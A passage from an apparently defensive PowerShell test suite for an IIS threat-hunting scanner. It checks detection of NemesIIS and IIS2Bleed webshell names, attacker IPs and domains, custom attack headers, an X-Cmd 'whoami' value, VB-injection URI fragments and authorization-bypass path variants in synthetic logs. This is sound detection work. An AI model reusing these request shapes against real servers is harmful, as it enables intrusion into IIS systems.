    Assert-True (@(Find-NemesTextIndicator 'ordinary output __EXIT__' $iocs | Where-Object value -eq '__EXIT__').Count -eq 0) 'Generic exit marker is not a standalone text finding'
    Assert-True (Test-NemesFileContentMarker 'output KH-END complete') 'Field Effect KH-END file content marker'
    Assert-True (-not (Test-NemesFileContentMarker 'unrelated output')) 'Unrelated TEMP file content does not match KH-END'
    Assert-True (Test-NemesSentinelOneWebshellName 'fm_abc123.aspx') 'SentinelOne fm_<hex>.aspx name'
    Assert-True (Test-NemesSentinelOneWebshellName 'Core_v123.aspx') 'SentinelOne Core_v<digits>.aspx name'
    Assert-True (-not (Test-NemesSentinelOneWebshellName 'fm_nothex.aspx')) 'SentinelOne fm_ pattern requires hex'
    Assert-True (-not (Test-NemesSentinelOneWebshellName 'Core_v1x.aspx')) 'SentinelOne Core_v pattern requires digits'
    Assert-True (Test-NemesVtiWebshellPath 'C:\inetpub\wwwroot\aspnet_client\system_web\_vti_a1b2c3.aspx') 'Huntress VTI webshell path'
    Assert-True (Test-NemesWebshellFilename '_vti_a1b2c3.aspx') 'Huntress VTI filename pattern'
    Assert-True (Test-NemesWebshellFilename 'fm_ab12ff.aspx') 'SentinelOne fm filename pattern'
    Assert-True (Test-NemesWebshellFilename 'Core_v12345.aspx') 'SentinelOne Core_v filename pattern'
    Assert-True (-not (Test-NemesWebshellFilename '_vti_bad.aspx')) 'VTI filename requires six hex characters'
    Assert-True (Test-NemesVtiWebshellPath '/Config/subdir/_VTI_ABCDEF.aspx?x=1') 'Huntress VTI request path is case-insensitive'
    Assert-True (-not (Test-NemesVtiWebshellPath '/Config/subdir/_vti_a1b2c.aspx')) 'VTI filename requires six hex characters'
    Assert-True (-not (Test-NemesVtiWebshellPath '/images/_vti_a1b2c3.aspx')) 'VTI filename requires a reported ASP.NET-sensitive directory'
    Assert-True (Test-NemesFieldEffectWebshellPath 'C:\inetpub\wwwroot\w12ab34cd.aspx') 'Field Effect w<8hex>.aspx webshell path'
    Assert-True (-not (Test-NemesFieldEffectWebshellPath 'C:\inetpub\wwwroot\site\w12ab34c.aspx')) 'Field Effect webshell name requires eight hex characters'
    Assert-True (-not (Test-NemesFieldEffectWebshellPath 'C:\temp\w12ab34cd.aspx')) 'Field Effect path is limited to inetpub\wwwroot'
    $defenderNemes = Test-NemesDefenderDetection 'Exploit:Python/CVE-2026-142748.B!dha' '2147984129'
    Assert-True ($defenderNemes.Rule -eq 'DEFENDER-NEMESIIS-DETECTION' -and $defenderNemes.Vulnerability -eq 'CVE-2026-142748') 'Microsoft signature classified as NemesIIS'
    foreach ($variant in @('A!gen', 'A!exchg', 'A!sp', 'BB', 'BC', 'BD')) {
        $signature = Test-NemesDefenderDetection "Exploit:Script/IISNemes.$variant" ''
        Assert-True ($signature.Rule -eq 'DEFENDER-NEMESIIS-DETECTION') "Microsoft Exploit:Script/IISNemes.$variant signature"
    }
    foreach ($name in @('Trojan:Win64/Convagent.DA!MTB', 'Trojan:Win64/Convagent.DB!MTB', 'Worm:Win32/IISNemes.A')) {
        Assert-True ((Test-NemesDefenderDetection $name '').Rule -eq 'DEFENDER-NEMESIIS-DETECTION') "Microsoft $name campaign detection"
    }
    Assert-True ($null -eq (Test-NemesDefenderDetection 'Exploit:Script/IISNemes.UNKNOWN' '')) 'Unknown IISNemes variant is not implicitly classified'
    $defenderBleed = Test-NemesDefenderDetection 'Exploit:Python/CVE-2026-145705.FA!MTB' '2147984083'
    Assert-True ($defenderBleed.Rule -eq 'DEFENDER-IIS2BLEED-DETECTION' -and $defenderBleed.Vulnerability -eq 'CVE-2026-145705') 'Microsoft IIS2Bleed signature kept separate'
    $defender105519 = Test-NemesDefenderDetection 'Exploit:Script/IISLeak.A' ''
    Assert-True ($defender105519.Rule -eq 'DEFENDER-CVE105519-DETECTION' -and $defender105519.Vulnerability -eq 'CVE-2026-105519') 'Microsoft CVE-2026-105519 script signature classified separately'
    $defenderBehavior = Test-NemesDefenderDetection 'Behavior:Win32/SharePointLoadShell.G' ''
    Assert-True ($defenderBehavior.Rule -eq 'DEFENDER-IIS-BEHAVIOR' -and $defenderBehavior.Vulnerability -eq 'Not CVE-specific') 'Microsoft IIS behavior signature kept non-CVE-specific'
    Assert-True (Test-NemesDefenderExclusionChange 'HKLM\SOFTWARE\Microsoft\Windows Defender\Exclusions\Paths\C:\ProgramData\netsvc = 0x0') 'Defender 5007 reports reported miner exclusion path'
    Assert-True (Test-NemesDefenderExclusionChange "New Value: Exclusions\Paths`nC:\ProgramData\netsvc\`n") 'Defender 5007 permits a trailing separator or newline'
    Assert-True (-not (Test-NemesDefenderExclusionChange 'HKLM\SOFTWARE\Microsoft\Windows Defender\Exclusions\Processes\C:\ProgramData\netsvc.exe = 0x0')) 'Defender 5007 requires path exclusions'
    Assert-True (-not (Test-NemesDefenderExclusionChange 'HKLM\SOFTWARE\Microsoft\Windows Defender\Exclusions\Paths\C:\ProgramData\netsvc-backup = 0x0')) 'Defender 5007 requires exact exclusion path boundary'
    Assert-True (@(Find-NemesTextIndicator '3f10a5073483b723fdfb6f36ad1f11acbd2fca72030a48696c4276b78c96fdcc batch_nemesis.py proxy2.plexmex1bcd.tech' $iocs |
            Where-Object source_id -eq 'hudson-second-operation').Count -eq 2) 'Hudson evidence hash and filename'
    Assert-True (@(Find-NemesTextIndicator 'C:\Windows\TEMP\EdgeComponentStaging\python-3.11.7-embed-amd64\pythonw.exe' $iocs |
            Where-Object { $_.type -eq 'filepath' -and $_.source_id -eq 'n-able' }).Count -eq 1) 'N-able embedded Python path'
    Assert-True (@(Find-NemesTextIndicator 'User-Agent: nemesiis-go' $iocs | Where-Object type -eq 'user_agent').value -contains 'nemesiis-go') 'HoneyLabs nemesiis-go User-Agent'
    $newIndicatorText = '103.169.206.73 i.jiancai008.com 160.30.50.123 192.163.172.224 x.trustx.cc nemesiis/2.0 autohunt/1.0 82467fa1aa78855efa7a82b6592481c5e249bd8aa6fc5a11a85177f0ddbf4836'
    Assert-True (@(Find-NemesTextIndicator $newIndicatorText $iocs).Count -eq 8) 'New Microsoft, AhnLab, Sophos and ReversingLabs indicators'
    Assert-True (@(Find-NemesTextIndicator '67.220.7.79' $iocs).Count -eq 0) 'Incorrect Rapid7 IPv4 is not retained'
    Assert-True (@(Find-NemesTextIndicator 'X-Trace-Id: 8620796c23fe3517f5235d17db347aff' $iocs | Where-Object source_id -eq 'benyoung-iis2bleed').Count -eq 1) 'Ben Young X-Trace-Id marker'
    Assert-True (@(Find-NemesTextIndicator '6949b92235070c9d53afbd7fa8837592207ab4e7942687de3260f504a8817819 DBA6791F415DADE18738C9F5211EE8E3397ED601DDFF13B65CD9270FE61200EC' $iocs |
            Where-Object { $_.type -eq 'sha256' -and $_.source_id -eq 'benyoung-iis2bleed' }).Count -eq 2) 'Ben Young IIS2Bleed-related evidence hashes'
    Assert-True (@(Find-NemesTextIndicator 'Troj/ASPShel-AH Troj/FleetAg-A ATK/RevSocks-D CXmal/KillAV-HU' $iocs |
            Where-Object { $_.type -eq 'marker' -and $_.source_id -eq 'sophos' }).Count -eq 4) 'Sophos exact threat names'
    Assert-True (@(Find-NemesTextIndicator '193.143.1.163 i.vietnam852.com NemesIIS-Audit/1.0' $iocs).Count -eq 3) 'New Sophos, Microsoft and Field Effect indicators'
    Assert-True (@(Find-NemesTextIndicator 'ja4=t13d251100_b78ed14e2fd0_d7f602814a2d' $iocs |
            Where-Object type -eq 'ja4').Count -eq 1) 'F5 JA4 fingerprint'
    Assert-True (@(Find-NemesTextIndicator 'X-Marker: PWNED-abc123' $iocs |
            Where-Object { $_.type -eq 'marker' -and $_.value -eq 'PWNED-' }).Count -eq 1) 'Field Effect PWNED response prefix'
    Assert-True (@(Find-NemesTextIndicator 'sources 189.24.66.66 and 95.135.181.100' $iocs |
            Where-Object { $_.type -eq 'ipv4' -and $_.source_id -eq 'honeylabs' }).Count -eq 2) 'HoneyLabs sensor source addresses'
    $data = ConvertFrom-NemesEventXml '<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event"><EventData><Data Name="NewProcessName">C:\Windows\cmd.exe</Data><Data Name="CommandLine">a&amp;b</Data><Data Name="ParentProcessName">w3wp.exe</Data></EventData></Event>'
    Assert-True ($data['CommandLine'] -eq 'a&b' -and $data['ParentProcessName'] -eq 'w3wp.exe') 'Event XML names and escaped command lines'
    $data = ConvertFrom-NemesEventXml '<Event><EventData><Data>3005</Data><Data>Cannot use a leading .. to exit above the top directory.</Data></EventData></Event>'
    Assert-True ($data['Data0'] -eq '3005' -and $data['Data1'] -like '*leading ..*') 'Unnamed positional event data is preserved'
    $log = Join-Path $temporary 'iis.log'
    @(
        '#Fields: time date sc-status cs-uri-stem c-ip cs-uri-query'
        "01:00:00 2026-12-09 500 $encoded 192.0.2.1 -"
        "01:00:00 2026-12-07 200 $encoded 192.0.2.1 -"
        '01:00:00 2026-12-09 200 /default.aspx 192.0.2.1 -'
        '#Fields: date time c-ip cs-uri-stem cs-uri-query sc-status'
        "2026-12-09 02:00:00 192.0.2.1 $encoded - 404"
    ) | Set-Content $log -Encoding UTF8
    $since = ([datetime]'2026-12-08T00:00:00Z').ToUniversalTime()
    $until = ([datetime]'2026-12-10T00:00:00Z').ToUniversalTime()
    $hits = @(Read-NemesW3CLog $log $since $until $iocs)
    Assert-True ($hits.Count -eq 2) 'W3C header changes and time window; include HTTP 500 and 404'
    Assert-True ($hits[0].Line -eq 2 -and $hits[1].Line -eq 6) 'Exact evidence line locations'
    Assert-True ($hits[0].TimeUtc.EndsWith('Z')) 'W3C event timestamps are UTC'
    $headerLog = Join-Path $temporary 'iis-headers.log'
    @(
        '#Fields: date time cs-uri-stem cs-uri-query c-ip cs(X-ATOUXL)'
        '2026-12-09 03:00:00 /site/page.aspx - 192.0.2.1 distribution-marker'
    ) | Set-Content $headerLog -Encoding UTF8
    $headerHits = @(Read-NemesW3CLog $headerLog $since $until $iocs | Where-Object Rule -eq 'IIS-X-ATOUXL-REQUEST')
    Assert-True ($headerHits.Count -eq 1 -and $headerHits[0].Indicator -eq 'X-ATOUXL=distribution-marker') 'Unit 42 X-ATOUXL custom header'
    @(
        '#Fields: date time cs-method cs-uri-stem cs-uri-query c-ip cs(X-Nemesis-Token)'
        '2026-12-09 03:00:01 POST /relay - 192.0.2.1 token'
        '2026-12-09 03:00:02 GET /relay - 192.0.2.1 token'
        '2026-12-09 03:00:03 POST /relay - 192.0.2.1 -'
        '#Fields: date time cs-method cs-uri-stem cs-uri-query c-ip cs-x-nemesis-token'
        '2026-12-09 03:00:04 post /relay - 192.0.2.1 token'
    ) | Set-Content $headerLog -Encoding UTF8
    $relayHeaderHits = @(Read-NemesW3CLog $headerLog $since $until $iocs | Where-Object Rule -eq 'HTTP-X-NEMESIS-TOKEN-POST')
    Assert-True ($relayHeaderHits.Count -eq 2 -and $relayHeaderHits[0].Line -eq 2 -and $relayHeaderHits[1].Line -eq 6) 'HarfangLab token requires POST and a retained nonempty header in either mapped field'
    Assert-True ($relayHeaderHits[0].SourceId -eq 'harfanglab' -and $relayHeaderHits[0].Indicator -eq 'POST with X-Nemesis-Token header') 'HarfangLab token finding identifies the header without copying its value into the indicator'
    @(
        '#Fields: date time cs-uri-stem cs-uri-query c-ip cs(X-C) cs(X-NT) cs(X-NemesIIS) cs(X-BEEWOS) cs(X-XPRKPD) cs(X-JBWHIR) sc(X-Marker)'
        '2026-12-09 03:01:00 /site/page.aspx - 192.0.2.1 a b deadbeef d e f PWNED-test'
    ) | Set-Content $headerLog -Encoding UTF8
    $allHeaderHits = @(Read-NemesW3CLog $headerLog $since $until $iocs |
        Where-Object Rule -in @('IIS-REPORTED-CUSTOM-HEADER', 'IIS-X-NEMESIIS-HEX-REQUEST', 'HTTP-X-MARKER-PWNED-RESPONSE'))
    Assert-True ($allHeaderHits.Count -eq 7) 'Reported Field Effect, SOCRadar and Unit 42 custom headers'
    Assert-True (($allHeaderHits.Indicator -join ' ') -match 'X-C=a' -and ($allHeaderHits.Indicator -join ' ') -match 'X-JBWHIR=f') 'Custom header names and values retained'
    Assert-True (@($allHeaderHits | Where-Object Rule -eq 'IIS-X-NEMESIIS-HEX-REQUEST').Count -eq 1) 'X-NemesIIS requires a hexadecimal request value'
    $pwned = @($allHeaderHits | Where-Object Rule -eq 'HTTP-X-MARKER-PWNED-RESPONSE')
    Assert-True ($pwned.Count -eq 1 -and $pwned[0].Severity -eq 'Warning') 'PWNED- response marker is a medium-confidence correlation'
    @(
        '#Fields: date time cs-uri-stem cs-uri-query c-ip cs(X-NemesIIS) sc(X-Marker)'
        '2026-12-09 03:02:00 /site/page.aspx - 192.0.2.1 not-hex OK'
    ) | Set-Content $headerLog -Encoding UTF8
    $invalidHeaderValues = @(Read-NemesW3CLog $headerLog $since $until $iocs |
        Where-Object Rule -in @('IIS-X-NEMESIIS-HEX-REQUEST', 'HTTP-X-MARKER-PWNED-RESPONSE'))
    Assert-True ($invalidHeaderValues.Count -eq 0) 'Special headers require the reported hexadecimal and PWNED- value shapes'
    @(
        '#Fields: date time c-ip cs-method cs-uri-stem cs-uri-query cs(User-Agent) cs(Range) sc-status'
        '2026-12-09 03:02:01 192.0.2.1 GET /file.bin - Scanner 500-999 404'
        '2026-12-09 03:02:02 192.0.2.1 GET /file.bin - Scanner bytes=0-99,200-299 206'
    ) | Set-Content $headerLog -Encoding UTF8
    $rangeHits = @(Read-NemesW3CLog $headerLog $since $until $iocs |
        Where-Object Rule -eq 'IIS2BLEED-MULTIPART-RANGE-REQUEST')
    Assert-True ($rangeHits.Count -eq 1 -and $rangeHits[0].Line -eq 3) 'Multipart IIS Range header is reported when extended logging supplies it'
    @(
        '#Fields: date time c-ip cs-method cs-uri-stem cs-uri-query cs(User-Agent) sc-status'
        '2026-12-09 03:02:03 192.0.2.1 GET /test - Probe_CVE-2026-142748 404'
    ) | Set-Content $headerLog -Encoding UTF8
    $cveAgent = @(Read-NemesW3CLog $headerLog $since $until $iocs |
        Where-Object Rule -eq 'IIS-CVE-USERAGENT-PATTERN')
    Assert-True ($cveAgent.Count -eq 1) 'Generic CVE-2026-142748 User-Agent pattern'
    @(
        '#Fields: date time c-ip cs-method cs-uri-stem cs-uri-query sc-status'
        '2026-12-09 03:03:00 143.244.55.21 GET /owa/ - 404'
        '2026-12-09 03:03:01 143.244.56.21 GET /owa/ - 404'
    ) | Set-Content $headerLog -Encoding UTF8
    $owaScan = @(Read-NemesW3CLog $headerLog $since $until $iocs | Where-Object Rule -eq 'IIS-OWA-SCANNER-CIDR')
    Assert-True ($owaScan.Count -eq 1 -and $owaScan[0].Severity -eq 'High') 'Reported CIDR only matches /owa/ scanning from the subnet'
    @(
        '#Fields: date time cs-uri-stem cs-uri-query c-ip sc-status'
        '2026-12-09 03:02:00 /ClientWebServic/ - 192.0.2.1 404'
        '2026-12-09 03:02:01 /probe.aspz - 192.0.2.1 404'
    ) | Set-Content $headerLog -Encoding UTF8
    $shapeHits = @(Read-NemesW3CLog $headerLog $since $until $iocs |
        Where-Object Rule -in @('IIS-CLIENTWEBSERVIC-PROBE', 'IIS-ASPZ-EXTENSION-PROBE'))
    Assert-True ($shapeHits.Count -eq 2) 'Field Effect ClientWebServic and .aspz request patterns'
    $writer = [System.IO.File]::Open($log, [System.IO.FileMode]::Open, [System.IO.FileAccess]::ReadWrite,
        [System.IO.FileShare]::ReadWrite -bor [System.IO.FileShare]::Delete)
    try {
        Assert-True (@(Read-NemesW3CLog $log $since $until $iocs).Count -eq 2) 'Read an active W3C file while a writer holds it open'
    }
    finally { $writer.Dispose() }
    "undated $encoded" | Set-Content $log -Encoding UTF8
    $hits = @(Read-NemesW3CLog $log $since $until $iocs)
    Assert-True (@($hits | Where-Object Kind -eq 'Finding').Count -eq 1) 'Keep undated evidence'
    Assert-True (@($hits | Where-Object Kind -eq 'Gap').Count -eq 1) 'Explicit gap for missing W3C header'
    @(
        '#Fields: date time c-ip cs-method cs-uri-stem cs(Host) cs(User-Agent) sc-status'
        '2026-12-12 16:00:00 198.211.104.54 GET /favicon.ico google.com Chrome-120.0 200'
        '2026-12-12 16:00:01 198.211.104.54 GET /favicon.ico google.com Firefox 200'
    ) | Set-Content $log -Encoding UTF8
    $beacon = @(Read-NemesW3CLog $log ([datetime]'2026-12-12T00:00:00Z').ToUniversalTime() ([datetime]'2026-12-13T00:00:00Z').ToUniversalTime() $iocs |
        Where-Object Rule -eq 'RANSOMWARE-BEACON-REQUEST')
    Assert-True ($beacon.Count -eq 1 -and $beacon[0].Severity -eq 'High' -and $beacon[0].Line -eq 2) 'Huntress ransomware beacon request correlation'
    @(
        '#Fields: date time c-ip cs-method cs-uri-stem cs-uri-query cs(User-Agent) sc-status'
        '2026-12-12 16:00:02 198.51.100.9 GET /iispost.php - autohunt/1.0 404'
    ) | Set-Content $log -Encoding UTF8
    $autohunt = @(Read-NemesW3CLog $log ([datetime]'2026-12-12T00:00:00Z').ToUniversalTime() ([datetime]'2026-12-13T00:00:00Z').ToUniversalTime() $iocs |
        Where-Object Rule -eq 'IIS-AUTOHUNT-REQUEST')
    Assert-True ($autohunt.Count -eq 1 -and $autohunt[0].Severity -eq 'High') 'Autohunt User-Agent and /iispost.php request correlation'
    @(
        '#Fields: date time c-ip cs-method cs-uri-stem cs-uri-query cs(User-Agent) sc-status'
        "2026-12-12 16:00:02 198.51.100.9 GET /x%E2%80%9D%E2%80%A8y - Mozilla/5.0 404"
        '2026-12-12 16:00:03 198.51.100.9 GET /ordinary - Mozilla/5.0 404'
    ) | Set-Content $log -Encoding UTF8
    $mozillaUnicode = @(Read-NemesW3CLog $log ([datetime]'2026-12-12T00:00:00Z').ToUniversalTime() ([datetime]'2026-12-13T00:00:00Z').ToUniversalTime() $iocs |
        Where-Object Rule -eq 'IIS-MOZILLA-UNICODE-PATH')
    Assert-True ($mozillaUnicode.Count -eq 1 -and $mozillaUnicode[0].Line -eq 2) 'Mozilla/5.0 plus Unicode quote/line separator is a correlated request lead'
    @(
        '#Fields: date time c-ip cs-method cs-uri-stem cs-uri-query sc-status'
        '2026-12-12 16:00:04 198.51.100.9 GET /Windows/WinSxS/app/aspnet_webadmin/a%E2%80%9C/default.aspx - 404'
    ) | Set-Content $log -Encoding UTF8
    $aspWebAdmin = @(Read-NemesW3CLog $log ([datetime]'2026-12-12T00:00:00Z').ToUniversalTime() ([datetime]'2026-12-13T00:00:00Z').ToUniversalTime() $iocs |
        Where-Object Rule -eq 'IIS-REQUEST-ASPWEBADMIN-UNICODE')
    Assert-True ($aspWebAdmin.Count -eq 1 -and $aspWebAdmin[0].Severity -eq 'High') 'WinSxS aspnet_webadmin Unicode W3C request is High'
    @(
        '#Fields: date time c-ip c-port s-ip s-port cs-version cs-method cs-uri sc-status s-siteid s-reason s-queuename'
        "2026-12-09 03:00:00 192.0.2.9 50000 192.0.2.1 443 HTTP/1.1 GET $encoded 400 - BadRequest -"
        '2026-12-09 03:00:01 192.0.2.9 50001 192.0.2.1 443 HTTP/1.1 GET /ok 400 - BadRequest -'
    ) | Set-Content $log -Encoding UTF8
    $hits = @(Read-NemesW3CLog $log $since $until $iocs)
    Assert-True ($hits.Count -eq 1 -and $hits[0].Rule -eq 'IIS-REQUEST-INJECTION' -and $hits[0].Line -eq 2) 'HTTPERR injection detected on the correct line'
    # The predicate must use only cs-uri: here traversal appears in another field, VB code only in cs-uri.
    @(
        '#Fields: date time c-ip c-port s-ip s-port cs-version cs-method cs-uri sc-status s-siteid s-reason s-queuename'
        '2026-12-09 03:00:02 192.0.2.9 50002 192.0.2.1 443 HTTP/1.1 GET /x%E2%80%9D,1)%E2%80%A8Shared%20Sub%20New 400 - BadRequest /.../'
    ) | Set-Content $log -Encoding UTF8
    Assert-True (@(Read-NemesW3CLog $log $since $until $iocs).Count -eq 0) 'HTTPERR request predicate is limited to the cs-uri field'
    @(
        '#Fields: date time c-ip cs-method cs-uri-stem cs-uri-query sc-status cs(X-Cmd)'
        '2026-12-09 04:00:00 192.0.2.9 GET /default.aspx - 200 whoami'
        '2026-12-09 04:00:01 192.0.2.9 GET /default.aspx - 200 -'
    ) | Set-Content $log -Encoding UTF8
    $xcmd = @(Read-NemesW3CLog $log $since $until $iocs | Where-Object Rule -eq 'IIS-X-CMD-REQUEST')
    Assert-True ($xcmd.Count -eq 1 -and $xcmd[0].Line -eq 2 -and $xcmd[0].Indicator -eq 'X-Cmd=whoami') 'Custom X-Cmd field is reported without treating dash as a header'
    @(
        '#Fields: date time c-ip cs-method cs-uri-stem cs-uri-query sc-status'
        '2026-12-09 04:01:00 192.0.2.9 GET /aspnet_client/system_web/_vti_a1b2c3.aspx - 200'
        '2026-12-09 04:01:01 192.0.2.9 GET /images/_vti_a1b2c3.aspx - 200'
    ) | Set-Content $log -Encoding UTF8
    $vti = @(Read-NemesW3CLog $log $since $until $iocs | Where-Object Rule -eq 'IIS-VTI-WEBSHELL-REQUEST')
    Assert-True ($vti.Count -eq 1 -and $vti[0].Line -eq 2) 'VTI webshell request is directory-scoped'
    # IIS2Bleed correlation: short-name 404 then 206 from the same client within 30 seconds.
    $w3cHeader = '#Fields: date time s-ip cs-method cs-uri-stem cs-uri-query s-port c-ip sc-status sc-substatus sc-win32-status'
    @(
        $w3cHeader
        '2026-12-09 05:00:00 192.0.2.1 GET /assets/logo.png - 443 198.51.100.7 200 0 0'
        '2026-12-09 05:00:01 192.0.2.1 GET /WEB~1.CON - 443 198.51.100.7 404 0 0'
        '2026-12-09 05:00:03 192.0.2.1 GET /assets/logo.png - 443 198.51.100.7 206 0 998'
        '2026-12-09 05:00:04 192.0.2.1 GET /assets/logo.png - 443 198.51.100.8 206 0 998'
        '2026-12-09 05:10:00 192.0.2.1 GET /SITE~12.ASP - 443 198.51.100.9 404 0 0'
        '2026-12-09 05:10:05 192.0.2.1 GET /assets/logo.png - 443 198.51.100.9 206 0 0'
        '2026-12-09 05:20:00 192.0.2.1 GET /WEB~1.CON - 443 198.51.100.10 404 0 0'
        '2026-12-09 05:20:31 192.0.2.1 GET /assets/logo.png - 443 198.51.100.10 206 0 998'
        '2026-12-09 05:30:00 192.0.2.1 GET /docs/missing.aspx - 443 198.51.100.11 404 0 0'
        '2026-12-09 05:30:01 192.0.2.1 GET /assets/logo.png - 443 198.51.100.11 206 0 998'
        '2026-12-09 05:40:00 192.0.2.1 GET /WEB~1.CON - 443 198.51.100.12 404 0 2'
        '2026-12-09 05:40:01 192.0.2.1 GET /assets/logo.png - 443 198.51.100.12 206 0 998'
    ) | Set-Content $log -Encoding UTF8
    $bleed = @(Read-NemesW3CLog $log $since $until $iocs | Where-Object { $_.Rule -like 'IIS2BLEED-*' })
    Assert-True (@($bleed | Where-Object { $_.Rule -eq 'IIS2BLEED-OVERREAD' -and $_.Line -eq 4 -and $_.Severity -eq 'High' }).Count -eq 1) 'IIS2Bleed: short-name 404 then 206/998 from same client is High'
    Assert-True (@($bleed | Where-Object { $_.Rule -eq 'IIS2BLEED-PIVOT' -and $_.Line -eq 7 }).Count -eq 1) 'IIS2Bleed: 206 without 998 is a lower-severity pivot'
    Assert-True ($bleed.Count -eq 2) 'IIS2Bleed: other client, >30 s gap, non-short-name 404 and short-name 404 with Win32 2 are ignored'
    Assert-True ($bleed[0].Indicator -eq '/WEB~1.CON') 'IIS2Bleed: finding names the short-name path'
    $legacy = Join-Path $temporary 'legacy.log'
    @(
        '#Fields: date time c-ip cs-uri-stem sc-status'
        '2026-12-09 06:00:00 198.51.100.20 /WEB~1.CON 404'
        '2026-12-09 06:00:02 198.51.100.20 /a.png 206'
    ) | Set-Content $legacy -Encoding UTF8
    $legacyHits = @(Read-NemesW3CLog $legacy $since $until $iocs)
    Assert-True ($legacyHits.Count -eq 1 -and $legacyHits[0].Rule -eq 'IIS2BLEED-PIVOT' -and $legacyHits[0].Evidence -like '*win32=not logged*') 'IIS2Bleed: works without s-ip and sc-win32-status, as a pivot'
    # CVE-2026-105519: refused path followed by 200 on a variant, and cookieless tokens in paths.
    Assert-True ((Get-NemesPathKey '/Admin/(S(abc))/Report.aspx.') -eq '/admin/report.aspx') 'Path key removes cookieless token, trailing dot and case'
    Assert-True ((Get-NemesPathKey '/admin//.%2Freport.aspx') -eq '/admin/report.aspx') 'Path key collapses encoded and dot segments'
    $authLog = Join-Path $temporary 'auth.log'
    @(
        '#Fields: date time s-ip cs-method cs-uri-stem cs-uri-query cs-username c-ip sc-status'
        '2026-12-09 17:00:00 192.0.2.1 GET /admin/report.aspx - - 198.51.100.30 302'
        '2026-12-09 17:00:05 192.0.2.1 GET /admin/(S(x))/report.aspx - - 198.51.100.30 200'
        '2026-12-09 17:01:00 192.0.2.1 GET /admin/users.aspx - - 198.51.100.31 401'
        '2026-12-09 17:01:01 192.0.2.1 GET /admin/users.aspx - bob 198.51.100.31 200'
        '2026-12-09 17:01:02 192.0.2.1 GET /admin/users.aspx. - bob 198.51.100.31 200'
        '2026-12-09 17:02:00 192.0.2.1 GET /admin/edit.aspx - - 198.51.100.32 403'
        '2026-12-09 17:02:01 192.0.2.1 GET /admin/edit.aspx - - 198.51.100.32 200'
        '2026-12-09 17:02:02 192.0.2.1 GET /admin/edit.aspx. - - 198.51.100.33 200'
        '2026-12-09 17:03:00 192.0.2.1 GET /admin/tool.aspx - - 198.51.100.34 403'
        '2026-12-09 17:20:00 192.0.2.1 GET /admin/tool.aspx. - - 198.51.100.34 200'
        '2026-12-09 17:30:00 192.0.2.1 GET /app/(F(tok))/upload.ashx - - 198.51.100.35 404'
    ) | Set-Content $authLog -Encoding UTF8
    $authHits = @(Read-NemesW3CLog $authLog $since $until $iocs | Where-Object { $_.Rule -like 'CVE105519-*' })
    $bypass = @($authHits | Where-Object Rule -eq 'CVE105519-AUTHZ-BYPASS')
    Assert-True ($bypass.Count -eq 1 -and $bypass[0].Line -eq 3 -and $bypass[0].Severity -eq 'High') 'CVE-2026-105519: 302 then anonymous 200 on a path variant is High'
    Assert-True ($bypass[0].Evidence -like '*302 for /admin/report.aspx on line 2*') 'CVE-2026-105519: evidence names the refused request'
    $tokens = @($authHits | Where-Object Rule -eq 'CVE105519-COOKIELESS-TOKEN')
    Assert-True ($tokens.Count -eq 2 -and $tokens[0].Severity -eq 'Warning' -and $tokens[0].Indicator -eq '/(S(x))') 'CVE-2026-105519: cookieless token in path is reported'
    Assert-True ($tokens[1].Severity -eq 'High' -and $tokens[1].Line -eq 12) 'CVE-2026-105519: cookieless token on .ashx is High'
    Assert-True ($authHits.Count -eq 3) 'CVE-2026-105519: authenticated user, same path, other client and >15 min gap are ignored'
    $staleLog = Join-Path $temporary 'stale.log'
    @('#Fields: date time c-ip cs-uri-stem cs-uri-query sc-status', '2026-12-09 18:00:00 198.51.100.36 /(X(A))/a/..?q=1 - 404') | Set-Content $staleLog -Encoding UTF8
    $staleHits = @(Read-NemesW3CLog $staleLog $since $until $iocs)
    Assert-True ($staleHits.Count -eq 1 -and $staleHits[0].Rule -eq 'IIS-REQUEST-COOKIELESS') 'NemesIIS cookieless finding is not duplicated as CVE-2026-105519'
    $formsExposure = Get-NemesFormsAuthExposure '<system.web><authentication mode="Forms" /><authorization><deny users="?" /></authorization></system.web>'
    Assert-True ($formsExposure.Forms -and $formsExposure.DenyAnonymous) 'Forms authentication and anonymous deny rule detected'
    $formsExposure = Get-NemesFormsAuthExposure '<authentication mode="Windows" /><!-- <authentication mode="Forms" /> --><deny users="bob" />'
    Assert-True (-not $formsExposure.Forms -and -not $formsExposure.DenyAnonymous) 'Commented Forms mode and named deny rules are ignored'
    Assert-True (Test-NemesExplicitMachineKey '<system.web><machineKey validationKey="0A1B2C" decryptionKey="3D4E" validation="SHA1" /></system.web>') 'Explicit machineKey detected'
    Assert-True (-not (Test-NemesExplicitMachineKey '<machineKey validationKey="AutoGenerate,IsolateApps" decryptionKey="AutoGenerate,IsolateApps" />')) 'AutoGenerate machineKey is not explicit'
    Assert-True (-not (Test-NemesExplicitMachineKey '<configuration><system.web /></configuration>')) 'No machineKey element'
    $aspTemp = Join-Path $temporary 'Temporary ASP.NET Files'
    $null = New-Item -ItemType Directory -Path $aspTemp
    $compiled = Join-Path $aspTemp 'App_Web_default.aspx.cdcab7d2.x1.dll'
    '' | Set-Content $compiled
    Assert-True (@(Get-NemesFileRule (Get-Item $compiled) $false $since $iocs).Rule -contains 'FILE-ASPNET-COMPILATION') 'Recent compilation artifact'
    $other = Join-Path $temporary 'App_Web_elsewhere.dll'
    '' | Set-Content $other
    Assert-True (@(Get-NemesFileRule (Get-Item $other) $false $since $iocs).Count -eq 0) 'Compilation rule limited to Temporary ASP.NET Files'
    $webFile = Join-Path $temporary 'recent-page.aspx'
    'Synthetic benign page' | Set-Content $webFile
    $file = Get-Item $webFile
    Assert-True (@(Get-NemesFileRule $file $true $since $iocs).Rule -contains 'FILE-RECENT-WEB') 'Recent web file'
    Assert-True (@(Get-NemesFileRule $file $false $since $iocs).Count -eq 0) 'Only web roots produce recent-web finding'
    $file.LastWriteTimeUtc = $since.AddDays(-2)
    $file.CreationTimeUtc = $since.AddDays(-2)
    $file.Refresh()
    Assert-True (@(Get-NemesFileRule $file $true ([datetime]::UtcNow.AddYears(1)) $iocs).Count -eq 0) 'Older web files do not match recent-web rule'
    $fieldEffectRoot = Join-Path $temporary 'inetpub\wwwroot'
    $null = New-Item -ItemType Directory -Path $fieldEffectRoot -Force
    $fieldEffectWebshell = Join-Path $fieldEffectRoot 'w1234abcd.aspx'
    'Synthetic benign page' | Set-Content $fieldEffectWebshell
    $fieldEffectRules = @(Get-NemesFileRule (Get-Item $fieldEffectWebshell) $true ([datetime]::UtcNow.AddYears(1)) $iocs)
